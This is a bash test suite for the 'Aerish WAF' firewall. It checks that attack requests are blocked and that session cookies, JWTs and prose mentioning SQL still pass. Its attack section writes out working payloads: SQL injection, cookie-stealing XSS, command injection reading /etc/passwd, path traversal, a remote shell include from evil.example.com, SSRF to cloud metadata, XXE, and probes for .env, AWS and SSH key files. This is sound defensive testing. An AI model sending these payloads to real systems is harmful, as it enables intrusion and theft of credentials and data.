#!/usr/bin/env bash
# ============================================================================
# Aerish WAF - Effectiveness Suite  (PROOF: blocks attacks, doesn't break apps)
# ----------------------------------------------------------------------------
# A self-documenting, CI-runnable, ZERO-dependency (bash + curl only) suite that
# makes the WAF's value PROVABLE two ways at once:
#
#   * As a CI GATE     - exits non-zero the moment an attack leaks OR a
#                        realistic legit request is falsely blocked.
#   * As a SALES DEMO  - `--demo` prints every case verbosely so a prospect can
#                        watch "attack -> 403, real app -> 200" live.
#
# It is a BROADER sibling of run.sh: same harness (same curl flags, same
# attack/legit PASS/FAIL/report pattern, same --target/--host handling, same
# exit-code contract) but with wider OWASP attack coverage AND a much stronger
# "low false-positive" story built from REAL framework traffic (NextAuth /
# Laravel / Django / Rails / Spring / PHP session+CSRF cookies, Bearer JWTs,
# prose that merely mentions SQL keywords, secret-looking values in fields the
# WAF is designed to exclude). Every legit case carries a one-line WHY a naive
# WAF false-positives it and why Aerish must let it through.
#
# It sends requests ONLY. It never mutates stack state (no config, no restarts).
#
# Usage:
#   TARGET=http://localhost:18080 tests/waf/effectiveness.sh
#   tests/waf/effectiveness.sh --target http://localhost:18080 --host api.aerish.test
#   tests/waf/effectiveness.sh --target http://localhost:18080 --demo   # live demo
#
# Env / flags:
#   TARGET            (env)  base URL of the WAF        (default http://localhost:18080)
#   HOST_HEADER       (env)  optional Host: header      (e.g. api.aerish.test)
#   TIMEOUT           (env)  per-request curl timeout   (default 10)
#   --target URL             same as TARGET
#   --host  HOST             same as HOST_HEADER
#   --timeout SECONDS        same as TIMEOUT
#   --demo                   verbose per-case output (curl args + result) for demos
#   --no-color               disable ANSI colors (also auto-off when not a TTY)
#   -h | --help              show help
#
# Exit codes:
#   0  WAF EFFECTIVE - every attack blocked, every legit request passed.
#   1  at least one attack LEAKED (was not blocked / 403).
#   2  no leaks, but a legit request was blocked (FALSE POSITIVE detected).
#   3  usage / preflight error (WAF unreachable, bad args).
#
# NOTE ON "pending managed-rules":
#   A few secret-file probes (e.g. /actuator/env) target the Aerish Managed
#   Rules surface that is NOT shipped yet. They are executed and REPORTED so this
#   file documents the expected future behavior, but they do NOT fail the suite
#   until the managed-rules layer lands (flip PENDING_MANAGED=0 to enforce).
# ============================================================================
set -u

# ---------------------------------------------------------------------------
# Defaults & argument parsing  (mirrors run.sh)
# ---------------------------------------------------------------------------
TARGET="${TARGET:-http://localhost:18080}"
HOST_HEADER="${HOST_HEADER:-}"
TIMEOUT="${TIMEOUT:-10}"
USE_COLOR="auto"
DEMO=0

# Managed-rules layer not shipped yet: report pending cases, don't fail on them.
# Flip to 0 once /actuator/env-style rules land to turn them into hard assertions.
PENDING_MANAGED=1

usage() {
  sed -n '2,52p' "$0" | sed 's/^# \{0,1\}//'
  exit "${1:-0}"
}

while [ $# -gt 0 ]; do
  case "$1" in
    --target)     TARGET="$2"; shift 2 ;;
    --target=*)   TARGET="${1#*=}"; shift ;;
    --host)       HOST_HEADER="$2"; shift 2 ;;
    --host=*)     HOST_HEADER="${1#*=}"; shift ;;
    --timeout)    TIMEOUT="$2"; shift 2 ;;
    --timeout=*)  TIMEOUT="${1#*=}"; shift ;;
    --demo)       DEMO=1; shift ;;
    --no-color)   USE_COLOR="off"; shift ;;
    -h|--help)    usage 0 ;;
    *) echo "unknown argument: $1" >&2; usage 3 ;;
  esac
done

# strip a trailing slash so we build clean URLs
TARGET="${TARGET%/}"

# ---------------------------------------------------------------------------
# Colors (auto-off when not a TTY or --no-color)  (mirrors run.sh)
# ---------------------------------------------------------------------------
if [ "$USE_COLOR" = "off" ] || { [ "$USE_COLOR" = "auto" ] && [ ! -t 1 ]; }; then
  RED=""; GRN=""; YEL=""; CYN=""; BLD=""; DIM=""; RST=""
else
  RED=$'\033[31m'; GRN=$'\033[32m'; YEL=$'\033[33m'; CYN=$'\033[36m'
  BLD=$'\033[1m'; DIM=$'\033[2m'; RST=$'\033[0m'
fi

hr()  { printf '%s\n' "${CYN}------------------------------------------------------------------${RST}"; }
bar() { printf '%s\n' "${BLD}${CYN}==================================================================${RST}"; }

# ---------------------------------------------------------------------------
# Shared curl invocation -> echoes the HTTP status code.  (mirrors run.sh)
# Common flags: silent, discard body, follow-no-redirect, host header (opt).
# ---------------------------------------------------------------------------
COMMON_CURL=(-s -o /dev/null -w '%{http_code}' --max-time "$TIMEOUT")
[ -n "$HOST_HEADER" ] && COMMON_CURL+=(-H "Host: ${HOST_HEADER}")

http_raw() { curl "${COMMON_CURL[@]}" "$@" 2>/dev/null; }

# In --demo mode, echo the curl invocation (minus the noisy common flags) so a
# viewer can see exactly what was sent. Never printed in normal/CI runs.
demo_echo() {
  [ "$DEMO" -eq 1 ] || return 0
  local shown=()
  local skip=0 a
  for a in "$@"; do
    if [ "$skip" -eq 1 ]; then skip=0; continue; fi
    case "$a" in
      -s|-o|/dev/null|-w|'%{http_code}'|--max-time) : ;;  # hide common flags
      "$TIMEOUT") : ;;
      *) shown+=("$a") ;;
    esac
  done
  printf "    ${DIM}\$ curl %s${RST}\n" "${shown[*]}"
}

# ---------------------------------------------------------------------------
# Preflight: is the WAF reachable at all?  (mirrors run.sh)
# ---------------------------------------------------------------------------
bar
printf '%s\n' "${BLD}${CYN}  Aerish WAF - effectiveness suite (attacks blocked / apps unbroken)${RST}"
bar
printf '  %-14s %s\n' "Target:"   "$TARGET"
printf '  %-14s %s\n' "Host hdr:" "${HOST_HEADER:-<none>}"
printf '  %-14s %s\n' "Demo:"     "$([ "$DEMO" -eq 1 ] && echo yes || echo no)"
echo ""

preflight="$(http_raw "${TARGET}/")"
if [ "$preflight" = "000" ]; then
  echo "${RED}  x Cannot reach the WAF at ${TARGET}${RST}"
  echo "    Is the stack up? (deployment/local: docker compose up -d; wait for healthy)"
  echo "    Override the target with:  TARGET=http://host:port tests/waf/effectiveness.sh"
  exit 3
fi
echo "${DIM}  preflight GET / -> HTTP ${preflight}${RST}"
echo ""

# ---------------------------------------------------------------------------
# Counters
# ---------------------------------------------------------------------------
att_total=0; att_blocked=0; att_leaked=0
leg_total=0; leg_passed=0; leg_blocked=0
pend_total=0; pend_blocked=0; pend_leaked=0
LEAK_LIST=""
FP_LIST=""

# ---------------------------------------------------------------------------
# Result helpers  (same contract as run.sh)
#
# attack <label> <curl-args...>
#   PASS (blocked) iff HTTP 403. Else LEAK (fails the suite, exit 1).
#
# pending <label> <curl-args...>
#   Managed-rules surface not shipped yet. Reported only:
#     - PENDING_MANAGED=1 (default): 403 => "would-block"; non-403 => "pending"
#       (documents expected behavior; never fails the suite).
#     - PENDING_MANAGED=0: behaves exactly like attack() (hard 403 assertion).
#
# legit <label> <curl-args...>
#   PASS iff NOT 403 (reached origin: 200/301/302/401/404 all fine - we assert
#   "not blocked", never an exact 200). A 403 is a FALSE POSITIVE (exit 2).
# ---------------------------------------------------------------------------
attack() {
  local label="$1"; shift
  local code; code="$(http_raw "$@")"
  att_total=$((att_total + 1))
  demo_echo "$@"
  if [ "$code" = "403" ]; then
    att_blocked=$((att_blocked + 1))
    printf "  ${GRN}%-9s${RST} %-38s -> ${GRN}%s${RST}\n" "BLOCKED" "$label" "$code"
  else
    att_leaked=$((att_leaked + 1))
    LEAK_LIST="${LEAK_LIST}    - ${label} (HTTP ${code}, expected 403)"$'\n'
    printf "  ${RED}%-9s${RST} %-38s -> ${RED}%s${RST}  ${YEL}(LEAK: expected 403)${RST}\n" "LEAK" "$label" "$code"
  fi
}

pending() {
  local label="$1"; shift
  if [ "$PENDING_MANAGED" -eq 0 ]; then
    attack "$label" "$@"
    return
  fi
  local code; code="$(http_raw "$@")"
  pend_total=$((pend_total + 1))
  demo_echo "$@"
  if [ "$code" = "403" ]; then
    pend_blocked=$((pend_blocked + 1))
    printf "  ${GRN}%-9s${RST} %-38s -> ${GRN}%s${RST} ${DIM}(managed-rule already blocks)${RST}\n" "WOULDBLK" "$label" "$code"
  else
    pend_leaked=$((pend_leaked + 1))
    printf "  ${YEL}%-9s${RST} %-38s -> ${YEL}%s${RST} ${DIM}(pending managed-rules; documents expected block)${RST}\n" "PENDING" "$label" "$code"
  fi
}

legit() {
  local label="$1"; shift
  local code; code="$(http_raw "$@")"
  leg_total=$((leg_total + 1))
  demo_echo "$@"
  if [ "$code" = "403" ]; then
    leg_blocked=$((leg_blocked + 1))
    FP_LIST="${FP_LIST}    - ${label} (HTTP 403)"$'\n'
    printf "  ${RED}%-9s${RST} %-38s -> ${RED}%s${RST}  ${YEL}(FALSE POSITIVE)${RST}\n" "BLOCKED" "$label" "$code"
  elif [ "$code" = "000" ]; then
    leg_blocked=$((leg_blocked + 1))
    FP_LIST="${FP_LIST}    - ${label} (transport error 000)"$'\n'
    printf "  ${RED}%-9s${RST} %-38s -> ${RED}%s${RST}  ${YEL}(no response)${RST}\n" "ERROR" "$label" "$code"
  else
    leg_passed=$((leg_passed + 1))
    local note=""
    case "$code" in
      200)         note="" ;;
      301|302|307) note=" ${DIM}(redirect, not WAF)${RST}" ;;
      401)         note=" ${DIM}(origin auth, not WAF)${RST}" ;;
      404)         note=" ${DIM}(origin 404, not WAF)${RST}" ;;
      *)           note=" ${DIM}(passed WAF, origin ${code})${RST}" ;;
    esac
    printf "  ${GRN}%-9s${RST} %-38s -> ${GRN}%s${RST}%b\n" "PASS" "$label" "$code" "$note"
  fi
}

# ===========================================================================
# PART A - ATTACKS THAT MUST BE BLOCKED  (expect 403)
# Broad OWASP coverage; every case here returns 403 on the shipping policy.
# All values are URL-encoded so curl sends them verbatim.
# ===========================================================================
echo "${BLD}A) Attacks that MUST be blocked${RST} ${DIM}(inspected at the WAF; expect 403)${RST}"
hr

# ---- SQL injection: union / boolean / time-based / comment-obfuscated ------
attack "SQLi: UNION SELECT exfil"     "${TARGET}/products?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users"
attack "SQLi: boolean OR 1=1--"       "${TARGET}/login?user=admin%27%20OR%201%3D1--%20-"
attack "SQLi: tautology 1' OR '1'='1" "${TARGET}/item?id=1%27%20OR%20%271%27%3D%271"
attack "SQLi: time-based SLEEP()"     "${TARGET}/i?id=1%27%20AND%20SLEEP%285%29--%20-"
attack "SQLi: /**/ comment-obfusc"    "${TARGET}/p?id=1%2F%2A%2A%2FuNiOn%2F%2A%2A%2FsElEcT%2F%2A%2A%2F1%2C2%2C3"
attack "SQLi: stacked DROP TABLE"     "${TARGET}/q?id=1%3B%20DROP%20TABLE%20users%3B--%20"
attack "SQLi: POST form body"         -X POST \
                                      -H "Content-Type: application/x-www-form-urlencoded" \
                                      --data "id=1' OR '1'='1" \
                                      "${TARGET}/login"

# ---- Password fields ---------------------------------------------------------
# A password field is no free pass: a complete attack in it is blocked (10000040, 10000041).
attack "SQLi: in a password field"    -H "Content-Type: application/x-www-form-urlencoded" \
                                      --data "username=alice&password=%27%20OR%201%3D1--%20-" "${TARGET}/login"
attack "XSS: in a password field"     -H "Content-Type: application/x-www-form-urlencoded" \
                                      --data "username=bob&password=p%40ss%3B--%3Cscript%3Ex%3C%2Fscript%3E" "${TARGET}/login"

# ---- Cross-site scripting: reflected / attr-breakout / event / svg ---------
attack "XSS: reflected <script>"      "${TARGET}/search?q=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E"
attack "XSS: attribute breakout"      "${TARGET}/c?x=%22%3E%3Cscript%3Ealert%281%29%3C%2Fscript%3E"
attack "XSS: <img onerror> handler"   "${TARGET}/c?x=%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E"
attack "XSS: <svg onload>"            "${TARGET}/c?x=%3Csvg%2Fonload%3Dalert%281%29%3E"
attack "XSS: <body onload> event"     "${TARGET}/c?x=%22%3E%3Cbody%20onload%3Dalert%281%29%3E"
attack "XSS: POST JSON body"          -X POST \
                                      -H "Content-Type: application/json" \
                                      --data '{"comment":"<script>alert(document.cookie)</script>"}' \
                                      "${TARGET}/api/comments"

# ---- RCE / command injection ----------------------------------------------
attack "RCE: ;cat /etc/passwd"        "${TARGET}/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd"
attack "RCE: \$(cat /etc/passwd)"     "${TARGET}/run?cmd=%24%28cat%20%2Fetc%2Fpasswd%29"
attack "RCE: backtick \`id\`"         "${TARGET}/run?cmd=%60id%60"
attack "RCE: pipe to sh"              "${TARGET}/run?cmd=cat%20%2Fetc%2Fpasswd%20%7C%20sh"

# ---- LFI / RFI + path traversal (encoded variants) ------------------------
attack "LFI: ../../etc/passwd"        "${TARGET}/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd"
attack "LFI: php://filter wrapper"    "${TARGET}/view?p=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php"
attack "RFI: remote http include"     "${TARGET}/load?page=http%3A%2F%2Fevil.example.com%2Fshell.txt"
attack "Traversal: ..%2f single-enc"  "${TARGET}/static?f=..%2f..%2f..%2fetc%2fpasswd"
attack "Traversal: ..%252f double-enc" "${TARGET}/static?f=..%252f..%252f..%252fetc%252fpasswd"
attack "Traversal: unicode %c0%ae"    "${TARGET}/static?f=%c0%ae%c0%ae%2f%c0%ae%c0%ae%2fetc%2fpasswd"

# ---- SSRF markers ----------------------------------------------------------
attack "SSRF: 169.254.169.254 metadata" "${TARGET}/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"
attack "SSRF: file:// scheme"          "${TARGET}/fetch?url=file%3A%2F%2F%2Fetc%2Fpasswd"

# ---- XXE (<!ENTITY> external-entity marker) -------------------------------
# Carried in a param and in a JSON leaf (both parse into ARGS and get inspected).
attack "XXE: <!ENTITY in param"       "${TARGET}/parse?xml=%3C!DOCTYPE%20foo%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22file%3A%2F%2F%2Fetc%2Fpasswd%22%3E%5D%3E"
attack "XXE: <!ENTITY in JSON body"   -X POST \
                                      -H "Content-Type: application/json" \
                                      --data '{"doc":"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"}' \
                                      "${TARGET}/api/import"

# ---- Scanner / bad-reputation User-Agents ---------------------------------
attack "Scanner UA: sqlmap"           -A "sqlmap/1.7-dev" "${TARGET}/"
attack "Scanner UA: nikto"            -A "Mozilla/5.00 (Nikto/2.1.6)" "${TARGET}/"
attack "Scanner UA: nuclei"           -A "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)" "${TARGET}/"

# ---- Protocol attacks: bad method / CRLF header injection -----------------
attack "Proto: bad method TRACK"      -X TRACK "${TARGET}/"
attack "Proto: CRLF header injection" "${TARGET}/redir?url=http%3A%2F%2Fevil%0d%0aSet-Cookie%3A%20x%3D1"

# ---- Secret-file / sensitive-path probes (Aerish Managed Rules surface) ----
# These CRS restricted-file rules block secret files by well-known name/ext.
attack "Secret: /.git/config"         "${TARGET}/.git/config"
attack "Secret: /.env"                "${TARGET}/.env"
attack "Secret: /.aws/credentials"    "${TARGET}/.aws/credentials"
attack "Secret: /wp-config.php.bak"   "${TARGET}/wp-config.php.bak"
attack "Secret: /.ssh/id_rsa"         "${TARGET}/.ssh/id_rsa"
# /actuator/env has no rule yet -> documents expected block once managed-rules ship.
pending "Secret: /actuator/env"       "${TARGET}/actuator/env"

echo ""

# ===========================================================================
# PART B - LEGIT TRAFFIC THAT MUST PASS  (expect NOT 403)
# The sellable half: realistic requests a NAIVE WAF wrongly blocks. Each case
# notes WHY a bad WAF false-positives it and why Aerish must let it through.
# "PASS" == any non-403 (200/301/302/401/404 all fine - origins vary).
# ===========================================================================
echo "${BLD}B) Legit traffic that MUST pass${RST} ${DIM}(reaches origin; PASS = not 403)${RST}"
hr

# ---- Framework session / CSRF cookies (opaque tokens full of --/'/;/base64) -
# WHY blocked by naive WAFs: base64url/JWE session tokens routinely contain `--`,
# `;`, `=` runs -> CRS 942440 "SQL comment sequence" fires on EVERY request once a
# user is logged in. Aerish excludes these cookie NAMES from injection inspection.
legit "Cookie: NextAuth session (has --)"  -H "Cookie: __Secure-next-auth.session-token=eyJhbGciOiJkaXIi--abc--_def.Qy9nZw--123" \
                                           "${TARGET}/dashboard"
legit "Cookie: NextAuth csrf-token"        -H "Cookie: __Host-next-auth.csrf-token=8f2a--b1c3%7Cd4e5--f6" \
                                           "${TARGET}/"
# WHY: Laravel encrypts the session + XSRF cookie (base64 of an AES payload) -> the
# ciphertext is full of comment/operator-looking byte runs; must not be inspected.
legit "Cookie: Laravel session + XSRF"     -H "Cookie: laravel_session=eyJpdiI6Ild--Ijoi; XSRF-TOKEN=eyJpdiI6--Rva2Vu" \
                                           "${TARGET}/"
# WHY: Django's signed sessionid is base64:timestamp:HMAC (colons + base64 runs)
# and csrftoken is a long token. Realistic opaque values must reach the app.
legit "Cookie: Django sessionid+csrftoken" -H "Cookie: sessionid=eyJfYXV0aF91c2VyX2lkIjoiNDIifQ:1r5xQe:Zx9kP0aB; csrftoken=Ab12Cd34Ef56Gh78Ij90Kl" \
                                           "${TARGET}/"
# WHY: Rails cookie sessions are base64(payload)==--HMAC - the `==` padding and
# `--` HMAC separator look like SQL padding/comment to a keyword WAF; must pass.
legit "Cookie: Rails _app_session"         -H "Cookie: _widget_app_session=dGVzdHNlc3Npb25kYXRhYmxvYg%3D%3D--1f2e3d4c5b6a7988" \
                                           "${TARGET}/"
# WHY: JSESSIONID/PHPSESSID are opaque IDs; some contain -- or +/= that trip
# comment/operator rules. Realistic values below carry no SQL structure and pass.
legit "Cookie: Spring JSESSIONID"          -H "Cookie: JSESSIONID=3F2504E0-4F89-11D3-9A0C-0305E82C3301" \
                                           "${TARGET}/"
legit "Cookie: PHP PHPSESSID"              -H "Cookie: PHPSESSID=8f3a9b2c1d4e5f6071829304a5b6c7d8" \
                                           "${TARGET}/"
# WHY: JWTs are three base64url segments joined by dots; segments commonly contain
# `--`. A header-scanning WAF that flags `--` as SQL-comment breaks every API call.
legit "Header: Authorization Bearer JWT"   -H "Authorization: Bearer eyJhbGci--OiJIUzI1NiJ9.eyJzdWIi--MTIzNDU2Nzg5MCJ9.SflKxwRJ--SMeKKF2QT4f" \
                                           "${TARGET}/api/me"

# ---- Legit content that merely LOOKS scary --------------------------------
# WHY: naive keyword WAFs block any body containing "SELECT"/"UPDATE"/"DELETE".
# This is prose ABOUT SQL, not an injectable statement - must pass.
legit "Body: article mentions SQL verbs"   -H "Content-Type: application/json" \
                                           --data '{"content":"Our SQL tutorial explains SELECT, UPDATE and DELETE for beginners."}' \
                                           "${TARGET}/api/articles"
# WHY: contains the English word "union" -> keyword WAFs (CRS 942xxx) flag it as
# SQL. It is prose with no SQL structure, so the semantic layer lets it through.
legit "Body: comment says 'union'"         -H "Content-Type: application/json" \
                                           --data '{"comment":"The workers union was strong and very well organized."}' \
                                           "${TARGET}/api/comments"
# WHY: "1 equals 1 is always true" is the classic tautology in plain English -> a
# keyword WAF cries SQLi; the semantic layer sees no injectable structure.
legit "Body: prose 'boolean 1 equals 1'"   -H "Content-Type: application/json" \
                                           --data '{"note":"In boolean logic, 1 equals 1 is always true, so the check never fails."}' \
                                           "${TARGET}/api/notes"
# WHY: a strong password has quotes, dashes and brackets. Rules that look for single
# characters block the login; Aerish only looks for a complete attack in this field.
legit "Field: strong password with symbols" -H "Content-Type: application/x-www-form-urlencoded" \
                                           --data "username=alice&password=Kopi%27Susu--%3B%3CManis%3E%232026%21" \
                                           "${TARGET}/login"
# WHY: CSRF token fields are opaque and carry -- runs; Aerish excludes them.
legit "Field: csrfToken with -- (excl)"    -H "Content-Type: application/x-www-form-urlencoded" \
                                           --data "csrfToken=aB3--dEf--9zQ&name=Jane" \
                                           "${TARGET}/form"
# WHY: /environment must NOT trip a `.env` secret-file rule (substring/prefix bugs).
legit "Path: /environment (not .env)"      "${TARGET}/environment"
# WHY: /documents must NOT trip a `.doc`/`.env` managed rule by loose matching.
legit "Path: /documents (not .doc rule)"   "${TARGET}/documents"
# WHY: multipart uploads look unusual; a jumpy WAF blocks the boundary/body. A
# small text/CSV upload is everyday app traffic and must pass.
legit "Upload: small multipart CSV"        -F "file=@-;filename=report.csv;type=text/csv" \
                                           "${TARGET}/upload" <<< "id,name
1,Jane Doe"

echo ""

# ===========================================================================
# SUMMARY & EXIT CODE
# ===========================================================================
bar
printf '%s\n' "${BLD}Summary${RST}"
hr

printf "  Attacks blocked : ${GRN}%d${RST}/%d" "$att_blocked" "$att_total"
if [ "$att_leaked" -gt 0 ]; then
  printf "    ${RED}LEAKED: %d${RST}\n" "$att_leaked"
else
  printf "    ${GRN}(none leaked)${RST}\n"
fi

printf "  Legit passed    : ${GRN}%d${RST}/%d" "$leg_passed" "$leg_total"
if [ "$leg_blocked" -gt 0 ]; then
  printf "    ${RED}FALSE POSITIVES: %d${RST}\n" "$leg_blocked"
else
  printf "    ${GRN}(no false positives)${RST}\n"
fi

if [ "$pend_total" -gt 0 ]; then
  printf "  Managed-rules   : ${YEL}%d pending${RST}, ${GRN}%d already blocked${RST}/%d ${DIM}(informational)${RST}\n" \
    "$pend_leaked" "$pend_blocked" "$pend_total"
fi

if [ -n "$LEAK_LIST" ]; then
  echo ""
  echo "  ${YEL}Attacks that leaked past the WAF:${RST}"
  printf '%s' "$LEAK_LIST"
fi
if [ -n "$FP_LIST" ]; then
  echo ""
  echo "  ${YEL}Legitimate requests blocked by the WAF (false positives):${RST}"
  printf '%s' "$FP_LIST"
fi
echo ""

# --- decide exit code -------------------------------------------------------
rc=0
if [ "$att_leaked" -gt 0 ]; then
  echo "${RED}${BLD}RESULT: WAF NOT EFFECTIVE - ${att_leaked}/${att_total} attack(s) leaked.${RST}"
  echo "  ${DIM}BLOCKED ${att_blocked}/${att_total} attacks, PASSED ${leg_passed}/${leg_total} legit.${RST}"
  rc=1
elif [ "$leg_blocked" -gt 0 ]; then
  echo "${YEL}${BLD}RESULT: FALSE POSITIVES DETECTED - ${leg_blocked}/${leg_total} legit request(s) blocked.${RST}"
  echo "  ${DIM}BLOCKED ${att_blocked}/${att_total} attacks, PASSED ${leg_passed}/${leg_total} legit.${RST}"
  rc=2
else
  echo "${GRN}${BLD}RESULT: WAF EFFECTIVE - BLOCKED ${att_blocked}/${att_total} attacks, PASSED ${leg_passed}/${leg_total} legit.${RST}"
  rc=0
fi
bar
exit "$rc"
